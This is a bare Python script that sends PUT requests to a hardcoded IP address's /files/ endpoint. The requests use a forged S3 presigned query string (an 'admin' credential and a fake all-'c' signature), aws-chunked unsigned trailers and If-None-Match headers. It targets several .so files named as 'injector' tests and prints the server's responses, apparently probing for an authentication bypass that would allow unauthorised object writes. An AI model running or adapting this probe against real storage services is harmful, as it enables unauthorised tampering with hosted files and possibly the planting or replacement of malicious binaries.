import base64, struct, zlib, time, requests
requests.packages.urllib3.disable_warnings()
P=None  # set to a {'http':..., 'https':...} proxy dict only if required
s=requests.Session(); s.trust_env=False
B='http://42.247.111.130:7080'
def crc32b64(d): return base64.b64encode(struct.pack('>I', zlib.crc32(d)&0xffffffff)).decode()
QS=('X-Amz-Algorithm=AWS4-HMAC-SHA256'
    '&X-Amz-Credential=admin%2F20261222%2Fus-east-1%2Fs3%2Faws4_request'
    '&X-Amz-Date=20261222T160000Z&X-Amz-Expires=300&X-Amz-SignedHeaders=host'
    '&X-Amz-Signature='+'c'*64)
def cond_put(key, data=b'x'):
    wire=(('%x'%len(data)).encode()+b'\r\n'+data+b'\r\n0\r\nx-amz-checksum-crc32:'+crc32b64(data).encode()+b'\r\n\r\n')
    H={'X-Amz-Content-Sha256':'STREAMING-UNSIGNED-PAYLOAD-TRAILER','Content-Encoding':'aws-chunked',
       'X-Amz-Decoded-Content-Length':str(len(data)),'X-Amz-Trailer':'x-amz-checksum-crc32',
       'Content-Type':'image/png','If-None-Match':'*'}
    return s.put(B+'/files/'+key+'?'+QS, data=wire, headers=H, proxies=P, timeout=25)

keys=[
 ('test_injector_wiki_so','2026/12/08/6b17acace4b03965ade0050e.so'),
 ('test_injector_reddit_so','2026/12/11/6b1bbd6be4b03965ade00513.so'),
 ('test_injector_insta_so','2026/12/07/6b161483e4b03965ade0050a.so'),
 ('test_injector_twitter_so','2026/12/08/6b17afc6e4b03965ade0050f.so'),
 ('test_png_control_exists','2026/12/14/6b1f8c85e4b03965ade00515.png'),
]
for name,k in keys:
    r=cond_put(k)
    print(f'## {name} {k} -> {r.status_code} etag={r.headers.get("ETag")} body={r.text[:180].replace(chr(10)," ")}')
    time.sleep(1.2)
